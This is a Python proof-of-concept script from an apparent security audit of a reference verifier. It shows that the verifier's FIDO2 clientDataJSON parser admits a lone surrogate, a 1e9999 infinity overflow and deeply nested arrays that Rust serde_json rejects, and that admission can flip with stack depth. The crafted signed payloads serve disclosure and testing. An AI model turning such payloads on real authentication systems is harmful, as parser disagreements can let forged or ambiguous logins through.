#!/usr/bin/env python3
"""
PoC 06 [HIGH]: `_parse_fido2_client_data()` (tools/seallink_ref.py:1308-1329) Violates
  Strict I-JSON (RFC 7493 / SPEC-01 §4.1) — Cross-Language Verification Split &
  Stack-Depth-Dependent Acceptance

Bug:
  1. Unpaired Unicode surrogates (`\\uD800`..`\\uDFFF`): Python `json.loads()` accepts
     `"\\uD800"`, violating RFC 7493 §2.1 I-JSON; Rust `serde_json` rejects it.
  2. Float overflow (`1e9999` -> `float('inf')`): Python `json.loads(..., parse_constant=...)`
     ONLY invokes `parse_constant` on literal `NaN`/`Infinity`/`-Infinity`, NOT on
     overflowing exponents like `1e9999`! Thus `Infinity` enters the parsed object,
     violating SPEC-01 §4.1 and RFC 7493 §2.2; Rust `serde_json` and Go `encoding/json`
     reject it.
  3. Unbounded container nesting depth: `client_data_hex` allows up to 2048 bytes (up to
     ~960 nested `[` arrays). Nesting depth 200 is ADMITTED by Python `seallink_ref.py`
     but REJECTED by Rust `serde_json` (default recursion limit 128), and near ~950 levels
     Python flips from ADMIT to WIRE_SIGNATURE purely based on caller Python stack depth
     (because `RecursionError` is caught by `except Exception: return None`!).
"""
from __future__ import annotations

import copy
import math
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc06:{label}".encode()).hex()


def _sign_raw_cd(payload: dict, sk: bytes, rp_id: str, cd_bytes: bytes) -> dict:
    pk = sl.p256_compressed_pubkey(sk)
    ad = sl.fido2_make_authenticator_data(rp_id, flags=0x05, sign_count=1)
    sig = sl.p256_sign_low_s(sl.sha256(ad + sl.sha256(cd_bytes)), sk)
    return {
        "payload": payload,
        "signatures": {
            "policy": {"alg": "fido2-es256", "m": 1, "pks": [pk], "rp_id": rp_id},
            "sigs": [{
                "authenticator_data_hex": ad.hex(),
                "client_data_hex": cd_bytes.hex(),
                "pk": pk,
                "sig": sig,
            }],
        },
    }


def main() -> None:
    fx = rm._base_invocation_fixture()
    chain = sv.ChainView(copy.deepcopy(fx["chain"]))
    now = chain.now
    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        enabled_modules={"core", "webauthn-fido2"},
    )
    sk = sl.deterministic_p256_privkey("poc06-p256")
    pk = sl.p256_compressed_pubkey(sk)

    def _run_case(label: str, make_cd):
        nonce = _h32(f"n-{label}")
        j = sv.FencedJournal(journal_id=_h32(f"j-{label}"))
        j.auth_nonces[nonce] = {"expires_at": now + 60, "issued_at": now, "service_id": "sso.example.org", "used": False}
        payload = {
            "auth_alg": "fido2-es256",
            "auth_pubkey": pk,
            "expires_at": now + 60,
            "genesis": GENESIS_MAIN,
            "issued_at": now,
            "network": "main",
            "nonce": nonce,
            "rp_id": "example.org",
            "service_id": "sso.example.org",
            "type": "seallink-auth-challenge/1",
        }
        ch = sl.base64url_nopad(sl.signing_digest(payload))
        cd_bytes = make_cd(ch)
        assert len(cd_bytes) <= 2048, f"cd_bytes too long: {len(cd_bytes)}"
        parsed = sl._parse_fido2_client_data(cd_bytes)
        env = _sign_raw_cd(payload, sk, "example.org", cd_bytes)
        ok_w, w_res = verifier.verify_wire_bytes(sl.jcs_encode(env))
        assert ok_w, f"wire check failed: {w_res}"
        res = verifier.verify_auth_challenge(env, chain, j, "sso.example.org")
        return parsed, res

    # 1. Lone surrogate \uD800 (forbidden by RFC 7493 §2.1 I-JSON & rejected by Rust serde_json)
    p1, r1 = _run_case(
        "lone-surrogate",
        lambda ch: (f'{{"type":"webauthn.get","challenge":"{ch}","origin":"https://sso.example.org","x":"\\uD800"}}').encode("utf-8"),
    )
    assert p1 is not None and ord(p1["x"][0]) == 0xD800
    assert r1.verdict == "ADMIT"
    print(f"[1] Lone surrogate \\uD800: parsed['x']=U+{ord(p1['x'][0]):04X} -> verify_auth_challenge={r1.verdict}")

    # 2. Overflowing float 1e9999 -> float('inf') bypassing parse_constant!
    p2, r2 = _run_case(
        "float-inf-overflow",
        lambda ch: (f'{{"type":"webauthn.get","challenge":"{ch}","origin":"https://sso.example.org","x":1e9999}}').encode("utf-8"),
    )
    assert p2 is not None and math.isinf(p2["x"])
    assert r2.verdict == "ADMIT"
    print(f"[2] Overflow float 1e9999: parsed['x']={p2['x']!r} (isinf={math.isinf(p2['x'])}) -> verify_auth_challenge={r2.verdict}")

    # 3. 200-level nesting (exceeds Rust serde_json default recursion limit 128!)
    p3, r3 = _run_case(
        "depth-200",
        lambda ch: (f'{{"type":"webauthn.get","challenge":"{ch}","origin":"https://sso.example.org","x":' + "[" * 200 + "]" * 200 + "}").encode("utf-8"),
    )
    assert p3 is not None and r3.verdict == "ADMIT"
    print(f"[3] Depth-200 nested array (exceeds serde_json limit 128): verify_auth_challenge={r3.verdict}")

    # 4. Stack-depth-dependent non-determinism on depth-900 clientDataJSON (< 2048 bytes!)
    cd_900 = ('{"type":"webauthn.get","challenge":"' + "A" * 43 + '","origin":"https://sso.example.org","x":' + "[" * 900 + "]" * 900 + "}").encode("utf-8")
    assert len(cd_900) <= 2048
    shallow_ok = sl._parse_fido2_client_data(cd_900) is not None

    def _call_at_depth(n: int):
        if n == 0:
            return sl._parse_fido2_client_data(cd_900) is not None
        return _call_at_depth(n - 1)

    deep_ok = _call_at_depth(120)
    print(f"[4] Depth-900 clientDataJSON ({len(cd_900)}B <= 2048B): shallow_stack={shallow_ok}, +120_frames={deep_ok}")
    assert shallow_ok is True and deep_ok is False, f"Expected stack-depth flip, got {shallow_ok} vs {deep_ok}"

    print("\nCONFIRMED HIGH: _parse_fido2_client_data violates I-JSON on lone surrogates, 1e9999->Infinity, and unbounded nesting!")


if __name__ == "__main__":
    main()
